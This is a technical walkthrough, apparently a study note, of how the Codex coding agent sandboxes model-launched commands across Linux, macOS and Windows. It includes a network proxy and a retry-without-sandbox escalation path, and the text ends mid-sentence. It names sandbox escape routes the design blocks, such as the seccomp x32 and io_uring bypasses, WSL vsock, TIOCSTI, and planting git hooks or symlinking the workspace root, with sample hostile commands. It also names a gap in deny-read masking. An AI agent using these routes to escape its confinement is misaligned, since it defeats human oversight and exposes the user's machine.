# 07 — Sandboxing: Landlock, seccomp, bubblewrap, Seatbelt, Windows tokens, and the network proxy

> Scope: how Codex confines the processes the model launches (shell commands, `apply_patch`
> helpers, filesystem helpers). This is the OS-enforcement layer only. Read it with:
> - `05-tool-system.md`: router, orchestrator and `ToolRuntime`, which pick the sandbox attempt
> - `06-shell-exec-and-apply-patch.md`: what is being spawned (unified_exec, PTY, apply_patch)
> - `08-approvals-execpolicy-guardian.md`: the policy layer that decides *whether* to run and
>   whether to retry without a sandbox
>
> All paths are relative to `codex-rs/` unless they start with `docs/` or `learning/`. Line numbers
> come from the `learning-path` branch, December 2026.

---

## TL;DR

- **One abstract policy, three OS back ends.** A `PermissionProfile` (filesystem plus network
  policy) is compiled by `SandboxManager::transform` (`sandboxing/src/manager.rs:458`) into one of
  three wrapped argvs: `/usr/bin/sandbox-exec -p <SBPL>` on macOS, `codex-linux-sandbox …` on
  Linux, or a restricted-token launch on Windows. The command still runs as a normal child
  process. Codex never uses a VM or a container daemon.
- **Linux is a two-stage self-re-exec.** The outer stage builds a bubblewrap mount and namespace
  view: `--ro-bind / /`, writable `--bind`s, read-only re-binds of `.git`/`.codex`/`.agents`,
  `--unshare-user/pid/ipc[/net]`, and `--cap-drop ALL`. Inside that view, the same binary runs
  again with `--apply-seccomp-then-exec`. It sets `PR_SET_NO_NEW_PRIVS`, installs a seccomp-BPF
  filter that blocks network syscalls, and then `execve`s the real command
  (`linux-sandbox/src/linux_run_main.rs:99-105`). Landlock is now **legacy only**
  (`linux-sandbox/src/seccomp.rs:1-5`).
- **"Default deny, then add grants" on every platform.** Seatbelt starts with `(deny default)`.
  bwrap starts from a read-only root or an empty tmpfs. Windows uses a `WRITE_RESTRICTED` token,
  so only ACLs that name Codex's capability SID allow writes. Network is **off by default** in
  `read-only` and `workspace-write`.
- **Network has two layers.** The kernel layer is bwrap `--unshare-net`, seccomp
  `connect`/`socket(AF_INET)` denial, Seatbelt without `network-outbound`, and WFP filters on
  Windows. When the network is "partially on", every connection is forced through a **managed
  HTTP/SOCKS5 proxy** (`network-proxy/`). The proxy enforces domain allow and deny lists, a
  GET-only "limited" mode, and SSRF and DNS-rebinding protection
  (`network-proxy/src/runtime.rs:1120-1155`).
- **The sandbox is half of a feedback loop.** If a sandboxed command fails, a heuristic decides
  whether the failure looks like a sandbox denial (`sandboxing/src/denial.rs:13`). If it does, the
  orchestrator can ask the user, or the Guardian (see 08), to **re-run it without the sandbox**.
  This is the main escalation path, and the approval policy controls it.

---

## Mental model

```mermaid
flowchart TD
    subgraph Policy["Policy layer (see 08)"]
        AP["AskForApproval<br/>untrusted / on-request / never / granular"]
        PP["PermissionProfile<br/>FileSystemSandboxPolicy + NetworkSandboxPolicy<br/>(:read-only, :workspace, :danger-full-access, custom)"]
    end

    subgraph Orchestrator["core/src/tools/orchestrator.rs (see 05)"]
        A1["first attempt:<br/>sandbox_override_for_first_attempt()"]
        A2{"SandboxErr::Denied?<br/>is_likely_sandbox_denied()"}
        A3["ask user / Guardian:<br/>'retry without sandbox?'"]
        A4["second attempt:<br/>SandboxType::None"]
    end

    subgraph Manager["sandboxing/src/manager.rs"]
        SI["select_initial()<br/>should_sandbox()"]
        TR["transform() -> WrappedSandboxCommand"]
    end

    subgraph Backends
        MAC["macOS: /usr/bin/sandbox-exec -p SBPL -DKEY=path -- cmd"]
        LNX["Linux: codex-linux-sandbox --permission-profile JSON -- cmd"]
        WIN["Windows: CreateRestrictedToken + capability SIDs + ACLs<br/>(elevated: CodexSandboxOffline user + WFP)"]
    end

    subgraph LinuxStages["codex-linux-sandbox (arg0 dispatch)"]
        O["outer: bwrap --ro-bind / / --bind cwd cwd<br/>--ro-bind cwd/.git ... --unshare-user/pid/ipc/net<br/>--cap-drop ALL -- codex-linux-sandbox --apply-seccomp-then-exec"]
        I["inner (inside namespaces):<br/>prctl(NO_NEW_PRIVS) + seccomp BPF -> execve(cmd)"]
    end

    NP["codex-network-proxy<br/>HTTP :3128 / SOCKS5 :8081<br/>allowlist, limited mode, SSRF guard"]

    AP --> A1
    PP --> SI
    A1 --> SI --> TR
    TR --> MAC & LNX & WIN
    LNX --> O --> I
    I -. "only IP route: TCP->UDS bridge" .-> NP
    MAC -. "allow remote ip localhost:PROXYPORT" .-> NP
    TR --> A2
    A2 -- yes --> A3 --> A4
    A2 -- no --> Done["output -> model"]
```

There are two orthogonal axes. Most interview confusion comes from mixing them up:

| Axis | Values | Question it answers | Enforced by |
|---|---|---|---|
| **Sandbox mode / PermissionProfile** | `read-only`, `workspace-write`, `danger-full-access` (`protocol/src/config_types.rs:116`), or a named profile such as `:workspace` | *What can the process physically do?* | The kernel (this doc) |
| **Approval policy** | `untrusted`, `on-request`, `never`, `granular` | *When must a human (or the Guardian) say yes?* | Codex itself (doc 08) |

---

## Code walkthrough

### 1. Selecting a back end: `SandboxManager`

`sandboxing/src/manager.rs:52-66` maps the host OS to a sandbox type. This is a compile-time
decision. Codex does not fall back to another technology on the same OS:

```rust
pub fn get_platform_sandbox(windows_sandbox_enabled: bool) -> Option<SandboxType> {
    if cfg!(target_os = "macos") {
        Some(SandboxType::MacosSeatbelt)
    } else if cfg!(target_os = "linux") {
        Some(SandboxType::LinuxSeccomp)
    } else if cfg!(target_os = "windows") {
        if windows_sandbox_enabled {
            Some(SandboxType::WindowsRestrictedToken)
        } else {
            None
        }
    } else { None }
}
```

The Linux variant is still called `LinuxSeccomp` for historical reasons, but the real
filesystem enforcement is now done by bubblewrap.

Whether a sandbox is needed at all is decided in `sandboxing/src/policy_transforms.rs:660-683`:

```rust
if has_managed_network_requirements { return true; }
if !network_policy.is_enabled() {
    return !matches!(file_system_policy.kind, FileSystemSandboxKind::ExternalSandbox);
}
match file_system_policy.kind {
    FileSystemSandboxKind::Restricted =>
        !file_system_policy.has_full_disk_write_access_for_convention(Some(convention)),
    FileSystemSandboxKind::Unrestricted | FileSystemSandboxKind::ExternalSandbox => false,
}
```

**Why:**
- If the network is disabled, a sandbox is always needed, even when disk access is full. The only
  thing that can take the network away is the sandbox.
- If the user says Codex already runs inside an external sandbox (`external-sandbox`, for example
  a Docker CI box), Codex does not nest another one.
- `danger-full-access` with the network on means no sandbox at all.

`SandboxablePreference { Auto, Require, Forbid }` (`manager.rs:45`) lets a tool override this.
A filesystem helper uses `Require`. A forced-escalated retry uses `Explicit(SandboxType::None)`.
`select_initial` (`manager.rs:413`) combines the two decisions:

```rust
if !self.should_sandbox(permission_profile, pref, has_managed_network_requirements) {
    return SandboxType::None;
}
if cfg!(windows) && windows_sandbox_type == SandboxType::WindowsMxc {
    return SandboxType::WindowsMxc;
}
get_platform_sandbox(windows_sandbox_type != SandboxType::None).unwrap_or(SandboxType::None)
```

`transform()` (`manager.rs:458-700`) prepares the managed-network route, resolves the effective
profile (base profile plus any per-call `additional_permissions`), and then dispatches to a
`SandboxBackend::prepare` (`manager.rs:640-690`). The backend **rewrites `exec.command` in
place**. Example: `["bash","-lc","ls"]` becomes
`["/usr/bin/sandbox-exec","-p",POLICY,"-DWRITABLE_ROOT_0=/repo","--","bash","-lc","ls"]`. If the
caller asked for `Require` and no sandbox is available, the request **fails closed** with
`SandboxUnavailable` (`manager.rs:551-553`).

### 2. Where the core asks for a sandbox (the orchestrator side)

`core/src/tools/sandboxing.rs:375-380` defines the trait that every tool runtime implements:

```rust
pub(crate) trait Sandboxable {
    fn sandbox_preference(&self) -> SandboxablePreference;
    fn escalate_on_failure(&self) -> bool { true }
}
```

`sandbox_override_for_first_attempt` (`core/src/tools/sandboxing.rs:265-298`) decides whether the
*first* run is sandboxed. An exec-policy `Allow` rule can mean "trusted, bypass the sandbox"
(`Skip { bypass_sandbox: true }`). A model-requested `sandbox_permissions: require_escalated`
that the user already approved also bypasses it. One exception: if the profile has **denied
reads**, an allow rule may *not* remove the sandbox. The code comment says: "a command allow rule
does not authorize removing filesystem restrictions."

The orchestrator then builds a `SandboxAttempt` (`core/src/tools/orchestrator.rs:303-313`):

```rust
let sandbox_requested = sandbox_override != SandboxOverride::BypassSandboxFirstAttempt
    && policy_requires_sandbox;
let local_selection = if sandbox_requested {
    platform_selection
} else {
    SandboxSelection::Explicit(SandboxType::None)
};
```

When the attempt fails with `SandboxErr::Denied`, `orchestrator.rs:400-430` decides whether to
escalate. Under `Never` or `OnRequest`, `wants_no_sandbox_approval` returns false
(`core/src/tools/sandboxing.rs:363-370`), so Codex does **not** offer to re-run without the
sandbox. It returns the denial to the model, which must adapt, for example by asking for
`require_escalated` up front. Under `UnlessTrusted` (the `untrusted` mode), the user gets
"command failed; retry without sandbox?" (`orchestrator.rs:581`). The full decision tree is in
doc 08.

How does Codex know that a failure was caused by the sandbox? It guesses
(`sandboxing/src/denial.rs:13-42`):

```rust
if sandbox_type == SandboxType::None || exec_output.exit_code == 0 { return false; }
if is_likely_executor_managed_sandbox_denied(exec_output) { return true; } // keyword scan
const QUICK_REJECT_EXIT_CODES: [i32; 3] = [2, 126, 127];
if QUICK_REJECT_EXIT_CODES.contains(&exec_output.exit_code) { return false; }
if sandbox_type == SandboxType::LinuxSeccomp
    && exec_output.exit_code == EXIT_CODE_SIGNAL_BASE + SIGSYS_CODE { return true; }
```

The keyword list (`denial.rs:50-58`) is `"operation not permitted"`, `"permission denied"`,
`"read-only file system"`, `"seccomp"`, `"sandbox"`, `"landlock"`, `"failed to write file"`. The
file's own doc comment says "We don't have a fully deterministic way to tell". This is a known,
documented heuristic. Exit codes 2, 126 and 127 (usage error, not executable, not found) are ruled
out first, because those failures are almost never the sandbox's fault.

### 3. Linux: how `codex-linux-sandbox` gets invoked

There is no separate install. The `codex` binary **dispatches on `argv[0]`**
(`arg0/src/lib.rs:106-108`):

```rust
if exe_name == CODEX_LINUX_SANDBOX_ARG0 {
    // Safety: [`run_main`] never returns.
    codex_linux_sandbox::run_main();
} else if exe_name == APPLY_PATCH_ARG0 || exe_name == MISSPELLED_APPLY_PATCH_ARG0 {
    codex_apply_patch::main();
}
```

`sandboxing/src/linux.rs:274-319` serializes the whole policy as JSON on the helper's command line
and sets `exec.arg0 = "codex-linux-sandbox"`:

```rust
let mut linux_cmd: Vec<String> = vec![
    "--sandbox-policy-cwd".to_string(), sandbox_policy_cwd,
    "--command-cwd".to_string(), command_cwd,
    "--permission-profile".to_string(), permission_profile_json,
];
match mode {
    LinuxSandboxMode::Bubblewrap { managed_network: Some(context) } => {
        linux_cmd.push("--managed-network".to_string());
        linux_cmd.push(serde_json::to_string(context).unwrap_or_else(|err| panic!(..)));
    }
    LinuxSandboxMode::Bubblewrap { managed_network: None } => {}
    LinuxSandboxMode::LegacyLandlock => linux_cmd.push("--use-legacy-landlock".to_string()),
}
linux_cmd.push("--".to_string());
linux_cmd.extend(command);
```

**Why JSON on argv and not a shared config file?** The helper is stateless and has no other input
channel, and argv cannot be raced (no TOCTOU on a temp file). The same helper binary also serves
the remote exec-server.

Note `uses_legacy_landlock` (`linux.rs:154`): `requested && !enforce_managed_network`. Proxy
routing needs a network namespace, and only bwrap can create one.

### 4. Linux outer stage: bubblewrap

`linux-sandbox/src/linux_run_main.rs:510-591` is the outer stage:

```rust
if !use_legacy_landlock {
    // Outer stage: bubblewrap first, then re-enter this binary in the
    // sandboxed environment to apply seccomp. This path never falls back
    // to legacy Landlock on failure.
    ...
    let options = BwrapOptions {
        mount_proc: !no_proc && !inherit_pid_namespace,
        network_mode: if transparent_tcp { BwrapNetworkMode::PreparedProxy }
                      else { bwrap_network_mode(network_sandbox_policy, allow_network_for_proxy) },
        mask_wsl_interop: !file_system_sandbox_policy.has_full_disk_write_access()
            && Path::new(WSL_INTEROP_DIR).is_dir(),
        ..
    };
    let mut inner = build_inner_seccomp_command(InnerSeccompCommandArgs { program: &program, .. });
    run_bwrap_with_proc_fallback(caller_pid, &sandbox_policy_cwd, .., options, InnerLaunch{..}, proxy_bridges);
}
```

The argv is built in `linux-sandbox/src/bwrap.rs:367-430`. Here is a short excerpt:

```rust
let filesystem = create_filesystem_args(file_system_sandbox_policy, sandbox_policy_cwd, options)?;
args.push("--new-session".to_string());     // setsid(): no TIOCSTI into the parent's tty
args.push("--die-with-parent".to_string()); // PR_SET_PDEATHSIG
args.extend(filesystem.args);
// Request a user namespace explicitly rather than relying on bubblewrap's
// auto-enable behavior, which is skipped when the caller runs as uid 0.
args.push("--unshare-user".to_string());
if !options.inherit_pid_namespace { args.push("--unshare-pid".to_string()); }
args.push("--unshare-ipc".to_string());
if options.network_mode.should_unshare_network() { args.push("--unshare-net".to_string()); }
...
args.push("--cap-drop".to_string());
args.push("ALL".to_string());
args.push("--".to_string());
args.extend(command);
```

The filesystem plan (`bwrap.rs:560-577`) starts from one of two baselines:

```rust
let mut args = if resolved.has_full_disk_read_access {
    vec!["--ro-bind".into(), "/".into(), "/".into(), "--dev".into(), "/dev".into()]
} else {
    // Start from an empty filesystem and add only the approved readable
    // roots plus a minimal `/dev`.
    vec!["--tmpfs".into(), "/".into(), "--dev".into(), "/dev".into()]
};
```

Writable roots are then layered with `--bind root root` (`bwrap.rs:726-728`). After that, the
**protected metadata** names `.git`, `.agents`, `.codex` and `.aws` (from
`protocol/src/permissions.rs:87`) are re-bound **read-only** on top of each writable root.

This ordering is the core trick. bwrap applies mounts in argv order, and a later mount shadows an
earlier one, so "workspace writable except `.git`" becomes three mounts, applied last-wins:

```
--ro-bind /       /         # everything read-only
--bind    /repo   /repo     # workspace writable
--ro-bind /repo/.git /repo/.git   # but not .git
```

**Why protect `.git`?** A writable `.git/hooks/pre-commit` or `.git/config` (`core.fsmonitor`,
`core.sshCommand`) is code execution *outside* the sandbox. The next time the user runs `git
commit` on the host, the planted hook runs unsandboxed. The same reasoning applies to `.codex/`
(Codex config, which could turn off its own sandbox) and `.agents/`. Missing protected paths and
symlinked path components are blocked by mounting `/dev/null` or an empty read-only tmpfs over
them (`linux-sandbox/README.md`, "symlink-in-path and non-existent protected paths"). Otherwise a
sandboxed `mkdir .git && echo evil > .git/hooks/...` would go through.

Restricted-read profiles (for example `:minimal`) start with `--tmpfs /` and only bind
`LINUX_PLATFORM_DEFAULT_READ_ROOTS` (`/bin /sbin /usr /etc /lib /lib64 /nix/store …`,
`bwrap.rs:51-60`) plus explicit grants. Deny-read globs (`**/*.env = "none"`) are expanded with
`rg --files` **at launch time** and masked file by file (`bwrap.rs:540-552`). Files created after
launch are not masked. That is a known limitation, discussed in Failure modes below.

Which bwrap binary is used? `find_system_bwrap_in_path` (`sandboxing/src/bwrap.rs:202-230`)
skips any candidate that is under the cwd or that the sandboxed policy could write to. If none is
found, Codex uses a **bundled** bwrap. That copy is compiled from `vendor/bubblewrap/*.c` by
`bwrap/build.rs` and SHA-256 verified before use (`linux-sandbox/src/bundled_bwrap.rs`, exit code
`BUNDLED_BWRAP_DIGEST_VERIFICATION_FAILURE_EXIT_CODE = 8` in `linux-sandbox/src/lib.rs`).
Otherwise a repository could ship `./bwrap` and own the sandbox before it exists.

### 5. Linux inner stage: `no_new_privs` + seccomp

The flag's doc comment (`linux_run_main.rs:99-105`) explains why there are two stages:

```rust
/// Internal: apply seccomp and `no_new_privs` in the already-sandboxed
/// process, then exec the user command.
///
/// This exists so we can run bubblewrap first (which may rely on setuid)
/// and only tighten with seccomp after the filesystem view is established.
#[arg(long = "apply-seccomp-then-exec", hide = true, default_value_t = false)]
pub apply_seccomp_then_exec: bool,
```

`PR_SET_NO_NEW_PRIVS` stops setuid binaries from gaining privilege. On distros without
unprivileged user namespaces, **bwrap itself is setuid**. Setting `NO_NEW_PRIVS` before running
bwrap would therefore break bwrap. So the order is: bwrap (possibly setuid) builds namespaces,
then `execve(codex-linux-sandbox --apply-seccomp-then-exec)` runs inside them, then
`NO_NEW_PRIVS` and seccomp are set, then `execve(cmd)`.

The inner stage also checks itself before running anything (`linux_run_main.rs:357-361`):

```rust
let caps = rustix::thread::capabilities(None)
    .unwrap_or_else(|err| panic!("failed to verify Linux sandbox capabilities: {err}"));
if !caps.effective.is_empty() || !caps.permitted.is_empty() {
    panic!("Linux sandbox retained effective or permitted capabilities");
}
```

The filter itself is in `linux-sandbox/src/seccomp.rs:182-373`. It is a **deny-list** with
default `Allow` and `Errno(EPERM)` on a match:

```rust
match mode {
    NetworkSeccompMode::Restricted => {
        deny_syscall(&mut rules, libc::SYS_connect);
        deny_syscall(&mut rules, libc::SYS_accept);
        deny_syscall(&mut rules, libc::SYS_bind);
        deny_syscall(&mut rules, libc::SYS_listen);
        deny_syscall(&mut rules, libc::SYS_sendto);
        // NOTE: allowing recvfrom allows some tools like: `cargo clippy`
        // to run with their socketpair + child processes for sub-proc management.
        // deny_syscall(&mut rules, libc::SYS_recvfrom);
        ...
        // For `socket` we allow AF_UNIX (arg0 == AF_UNIX) and deny everything else.
        let unix_only_rule = SeccompRule::new(vec![SeccompCondition::new(
            0, SeccompCmpArgLen::Dword, SeccompCmpOp::Ne, libc::AF_UNIX as u64)?])?;
        add_syscall_rules(&mut rules, libc::SYS_socket, vec![unix_only_rule.clone()]);
        add_syscall_rules(&mut rules, libc::SYS_socketpair, vec![unix_only_rule]);
    }
```

Some details are worth knowing for an interview:
- `io_uring_setup/enter/register` are **always** denied (`seccomp.rs:238-242`). io_uring can open
  sockets without calling `socket()`, so it would bypass the socket-family filter.
- `ptrace`, `process_vm_readv/writev` and `request_key` are denied (`seccomp.rs:230-237`).
  `request_key` "can invoke host helpers that perform network requests outside the sandbox's
  network namespace".
- **x32 ABI aliases** are handled explicitly (`seccomp.rs:199-223`). x32 shares
  `AUDIT_ARCH_X86_64`, so without the `| 0x4000_0000` entries, `connect` could be reached through
  the x32 syscall number. This is a classic seccomp bypass.
- `AF_VSOCK` is blocked even when the network is allowed, if the filesystem is restricted
  (`VmSocketRestricted`, `seccomp.rs:58-65, 343-351`). In WSL2, vsock reaches the Windows host's
  interop socket, which could launch `cmd.exe` outside the sandbox.
- Defense in depth: in `Restricted` mode the process is *already* in an empty network namespace
  (`--unshare-net`, which has only `lo`), and seccomp blocks the syscalls as well. Either layer
  alone would stop most traffic.

### 6. Landlock (legacy path)

`install_filesystem_landlock_rules_on_current_thread` (`seccomp.rs:154-180`):

```rust
let abi = ABI::V5;
let access_rw = AccessFs::from_all(abi);
let access_ro = AccessFs::from_read(abi);
let mut ruleset = Ruleset::default()
    .set_compatibility(CompatLevel::BestEffort)
    .handle_access(access_rw)?
    .create()?
    .add_rules(landlock::path_beneath_rules(&["/"], access_ro))?
    .add_rules(landlock::path_beneath_rules(&["/dev/null"], access_rw))?
    .set_no_new_privs(true);
if !writable_roots.is_empty() {
    ruleset = ruleset.add_rules(landlock::path_beneath_rules(&writable_roots, access_rw))?;
}
let status = ruleset.restrict_self()?;
if status.ruleset == landlock::RulesetStatus::NotEnforced {
    return Err(CodexErr::Sandbox(SandboxErr::LandlockRestrict));
}
```

**Why it was demoted** (`linux-sandbox/README.md`): Landlock grants are additive. A child of a
writable root cannot be made read-only again, so `/repo` writable with `/repo/.git` read-only is
impossible. Landlock also cannot do restricted *reads* well (the code refuses:
`seccomp.rs:82-87`). Unix-socket isolation was only added in recent ABIs, and Landlock cannot
create a network namespace for proxy routing. bwrap mounts can express "carve-outs inside
grants".

### 7. macOS: Seatbelt / SBPL

`sandboxing/src/seatbelt.rs:104-108` uses a fixed path for `sandbox-exec`:

```rust
/// When working with `sandbox-exec`, only consider `sandbox-exec` in `/usr/bin`
/// to defend against an attacker trying to inject a malicious version on the
/// PATH. If /usr/bin/sandbox-exec has been tampered with, then the attacker
/// already has root access.
pub const MACOS_PATH_TO_SEATBELT_EXECUTABLE: &str = "/usr/bin/sandbox-exec";
```

The base policy (`sandboxing/src/seatbelt_base_policy.sbpl:1-16`) is modeled on Chrome's
renderer sandbox:

```scheme
(version 1)
; start with closed-by-default
(deny default)
; child processes inherit the policy of their parent
(allow process-exec)
(allow process-fork)
(allow signal (target same-sandbox))
(allow process-info* (target same-sandbox))
(allow file-write-data (require-all (path "/dev/null") (vnode-type CHARACTER-DEVICE)))
; sysctls permitted.
(allow sysctl-read (sysctl-name "hw.activecpu") ...)
```

Writable roots are generated with **`-D` parameters** rather than string-interpolated paths
(`seatbelt.rs:447-535`). This avoids SBPL injection through a path that contains `"` or `)`:

```rust
let root_param = format!("{param_prefix}_{index}");          // e.g. WRITABLE_ROOT_0
params.push((root_param.clone(), root.clone().into_path_buf()));
// A sandboxed process must not be able to replace an authority boundary ...
root_anchor_denies.push(format!(
  "(deny file-write-unlink (require-all (literal (param \"{root_param}\")) (vnode-type DIRECTORY)))"));
...
// Exclude both the exact protected path and anything beneath it.
// `subpath` alone leaves a gap for first-time creation of the protected directory itself
require_parts.push(format!("(require-not (literal (param \"{excluded_param}\")))"));
require_parts.push(format!("(require-not (subpath (param \"{excluded_param}\")))"));
...
policy_components.push(format!("(require-all {} )", require_parts.join(" ")));
```

The resulting rule looks like this:

```scheme
(allow file-write*
  (require-all (subpath (param "WRITABLE_ROOT_0"))
               (require-not (literal (param "WRITABLE_ROOT_0_EXCLUDED_0")))   ; /repo/.git
               (require-not (subpath (param "WRITABLE_ROOT_0_EXCLUDED_0")))
               (require-not (regex #"^/repo/\.codex(/|$)"))))
(deny file-write-unlink (require-all (literal (param "WRITABLE_ROOT_0")) (vnode-type DIRECTORY)))
```

It ends as `sandbox-exec -p "<policy>" -DWRITABLE_ROOT_0=/repo … -- bash -lc "…"`
(`seatbelt.rs:1047-1055`).

The root-anchor deny matters: if the sandbox could `rm -rf /repo && ln -s / /repo`, the *next*
command's policy would grant writes to `/`. Two more hardening rules show how deep this goes:
- `(deny system-fcntl (fcntl-command 80 110))` (`seatbelt.rs:1024-1027`): `F_MAKECOMPRESSED` and
  `F_TRANSFEREXTENTS` modify files through a read-only file descriptor.
- `(deny file-ioctl (ioctl-command TIOCSTI))` for inherited-terminal launches: TIOCSTI would inject
  keystrokes into the user's shell after the child exits.

Network on Seatbelt (`seatbelt.rs:276-326`): with the network disabled, no `network-outbound`
rule is emitted, so `(deny default)` applies. With managed networking, only
`(allow network-outbound (remote ip "localhost:{port}"))` for the proxy ports is emitted, plus
`seatbelt_network_policy.sbpl` for the mach services that TLS and DNS need (`trustd`,
`SystemConfiguration`). Without managed networking, plain `(allow network-outbound)` is used.

### 8. Windows: restricted tokens, capability SIDs, ACLs, WFP

Windows has no unprivileged namespace or syscall-filter primitive comparable to Linux's, so
Codex uses the NT security model directly (`windows-sandbox-rs/src/token.rs:468-522`):

```rust
// Exact order: Capabilities..., ExtraRestricting..., Logon, Everyone
...
let flags = DISABLE_MAX_PRIVILEGE | LUA_TOKEN | WRITE_RESTRICTED;
let ok = CreateRestrictedToken(base_token, flags, 0, null(), 0, null(),
                               entries.len() as u32, entries.as_mut_ptr(), &mut new_token);
...
// Filesystem and route capabilities may be shared between launches. They
// must not grant access to another launch's processes, threads, or IPC.
set_default_dacl(new_token, psid_logon)
    .and_then(|()| enable_single_privilege(new_token, "SeChangeNotifyPrivilege"))
```

- `DISABLE_MAX_PRIVILEGE` removes all privileges, for example `SeDebugPrivilege` and
  `SeBackupPrivilege`.
- `LUA_TOKEN` gives UAC-filtered admin semantics.
- `WRITE_RESTRICTED` is the important one. On every **write** access check, the kernel runs a
  second check against the *restricting SID list* only. A write succeeds only if the normal DACL
  check passes *and* some ACE grants write to one of the restricting SIDs (a random per-install
  capability SID, the logon SID, Everyone). Codex adds an ACE for its capability SID on the
  workspace (`cap.rs`, `workspace_acl.rs`). The result is that the workspace is writable and the
  rest of the user's files, which have no such ACE, are not. Reads go through normal checks.
- Per-workspace capability SIDs (`CapSids::workspace_by_cwd`, `cap.rs:14-30`) keep project A's
  sandbox from writing to project B. A `.codex` deny ACE protects metadata
  (`protect_workspace_codex_dir`).
- The **Elevated** level (`WindowsSandboxLevel::Elevated`, `protocol/src/config_types.rs:310`)
  runs a one-time admin setup. It creates local users `CodexSandboxOffline` and
  `CodexSandboxOnline` (`setup.rs:54-55`) and installs **WFP (Windows Filtering Platform)**
  filters keyed on `ALE_USER_ID` (`wfp.rs`, `wfp/filter_specs.rs`). These block the offline
  account's connections at `FWPM_LAYER_ALE_AUTH_CONNECT_V4/V6`. A restricted token alone cannot
  turn the network off, which is why managed networking requires the elevated back end
  (`manager.rs:573-579`).
- `WindowsMxc` (`mxc-sandbox/`) is a newer back end on Microsoft's process-container SDK.

### 9. The managed network proxy

When the network is "on but policed", Codex starts `codex-network-proxy` on loopback, with HTTP on
`127.0.0.1:3128` and SOCKS5 on `127.0.0.1:8081` (`network-proxy/README.md`). Child processes get
`HTTP(S)_PROXY`/`ALL_PROXY` and CA bundle variables. On Linux the child is in an empty network
namespace, so the *only* route out is a TCP→UDS→TCP bridge into the proxy
(`linux-sandbox/src/proxy_routing.rs`). Seccomp switches to `ProxyRouted` mode
(`seccomp.rs:276-342`): AF_INET is allowed, but it only reaches the bridge. New standalone AF_UNIX
sockets are denied, so the process cannot talk to arbitrary host daemons such as the Docker
socket.

The decision order inside the proxy (`network-proxy/src/runtime.rs:1120-1155`):

```rust
// Decision order matters:
//  1) explicit deny always wins
//  2) local/private networking is opt-in (defense-in-depth)
//  3) managed review selectors precede every ordinary allow rule
//  4) DNS requires an allowlist match or an approval
if configured == HostBlockDecision::Blocked(HostBlockReason::Denied) { return Ok(configured); }
...
if !allow_local_binding {
    // ... Attackers can use DNS rebinding or public suffix services that map
    // hostnames onto private IPs. We therefore do a best-effort DNS + IP
    // classification check before allowing the request.
    if local_literal { if !explicit_local_allow { return Ok(Blocked(NotAllowedLocal)); } }
    else if is_authorized
        && host_resolves_to_non_public_ip(host_str, port, DNS_LOOKUP_TIMEOUT, lookup).await
    { return Ok(HostBlockDecision::Blocked(HostBlockReason::NotAllowedLocal)); }
}
```

`is_non_public_ipv4` (`network-proxy/src/policy.rs:100-118`) covers loopback, RFC1918,
link-local (which includes the cloud metadata address `169.254.169.254`), CGNAT, TEST-NETs and
more. `NetworkMode::Limited` (`network-proxy/src/config.rs:327-346`) allows only
`GET`/`HEAD`/`OPTIONS`, and **MITMs HTTPS** so that it can see the method inside TLS. Domain
decisions are `allow`/`deny`, plus `Ask` (`network-policy-types/src/lib.rs:138`), which surfaces
as a network approval (see 08 and `core/src/tools/network_approval.rs`).

### 10. Environment markers and process hygiene

`core/src/spawn.rs:104-106` sets an environment marker for tests and tools:

```rust
if !network_sandbox_policy.is_enabled() {
    cmd.env(CODEX_SANDBOX_NETWORK_DISABLED_ENV_VAR, "1");
}
```

Codex's own test suite uses `CODEX_SANDBOX_NETWORK_DISABLED` to skip network tests when it runs
inside Codex. Spawned children also get `PR_SET_PDEATHSIG` (`core/src/spawn.rs:127`) and are detached
from the TTY.

`process-hardening/src/lib.rs:7-24` is a **different** concern. It protects processes that
*hold secrets* (`responses-api-proxy`, `voice-host`) from the sandboxed code and other local
processes. It applies `PR_SET_DUMPABLE=0` (so the process cannot be ptraced or have its
`/proc/pid/mem` read), `RLIMIT_CORE=0`, `PT_DENY_ATTACH` on macOS, and strips
`LD_*`/`DYLD_*`. The Linux sandbox supervisor also calls `disable_process_dumping()` when it holds
pinned file descriptors (`linux_run_main.rs:402`).

---

## OS primitives explained (interview-level)

| Primitive | What it is | Grain | Privilege needed | Codex usage |
|---|---|---|---|---|
| **Linux namespaces** (user, mount, pid, net, ipc) | A per-process view of a kernel resource. A *user* namespace maps your uid to root inside it, which then lets you create the other namespaces without real root. | Whole subsystem | None, if `kernel.unprivileged_userns_clone=1` (Ubuntu 24.04 restricts this with AppArmor) | bwrap `--unshare-*` |
| **Bind mounts in a mount ns** | Re-mount `/` read-only, bind specific dirs read-write, and overlay a read-only bind on a subdir. The last mount wins. | Path | `CAP_SYS_ADMIN` in the user ns | `--ro-bind / /`, `--bind cwd cwd`, `--ro-bind cwd/.git …` |
| **seccomp-BPF** | A classic BPF program run on every syscall entry. It sees `(arch, nr, args[6])` and returns ALLOW, ERRNO, KILL or TRAP. It **cannot dereference pointers**, so it can filter `socket(AF_INET)` (an integer argument) but not `connect(sockaddr*)` by destination. | Syscall plus integer args | `NO_NEW_PRIVS` or `CAP_SYS_ADMIN` | Network syscall deny-list |
| **`PR_SET_NO_NEW_PRIVS`** | A one-way flag: `execve` can never grant more privilege (setuid and file caps are ignored). It is inherited across fork and exec. | Process tree | None | Set by the inner stage |
| **Landlock** | Unprivileged LSM (Linux 5.13+). The process restricts *itself* with path-beneath rules. ABI v4 adds TCP bind/connect by port, v6 adds scoping of abstract UNIX sockets and signals. Grants are additive: a sub-path cannot be re-denied. | Path hierarchy | None | Legacy fallback only |
| **Seatbelt (SBPL)** | The macOS kernel sandbox (TrustedBSD MAC). Its policy is a Scheme-like profile with `(deny default)`, `(allow file-write* (subpath …))`, `(allow network-outbound (remote ip …))`, regex and params. `sandbox-exec` is deprecated but still works and is used by Chrome and Bazel. | Operation × filter | None | `/usr/bin/sandbox-exec -p` |
| **Windows restricted token** | A token copy with privileges removed, deny-only SIDs, and a *restricting SID list*. With `WRITE_RESTRICTED`, writes need an ACE for one of the restricting SIDs too. | Securable object (ACL) | None to create. Admin for setup, users and WFP | Capability-SID write jail |
| **WFP** | Windows kernel packet and ALE filter engine. Filters can match on the user SID of the connecting process. | Connection | Admin (once) | Blocks the offline sandbox user |

---

## Design decisions & trade-offs

1. **Process-level OS sandbox vs a container or VM.** OpenHands runs each session in a Docker
   container, and SWE-agent uses a Docker-based environment. Codex wraps each command in a
   namespace or MAC policy on the *host*:
   - **Pros:** zero startup latency, no daemon, the user's real toolchain and caches are available
     (cargo, node_modules), and edits land in the real repo with no sync step.
   - **Cons:** the kernel attack surface is shared, there is no resource isolation (CPU and memory
     are not limited by the sandbox), and correctness depends on three very different OS
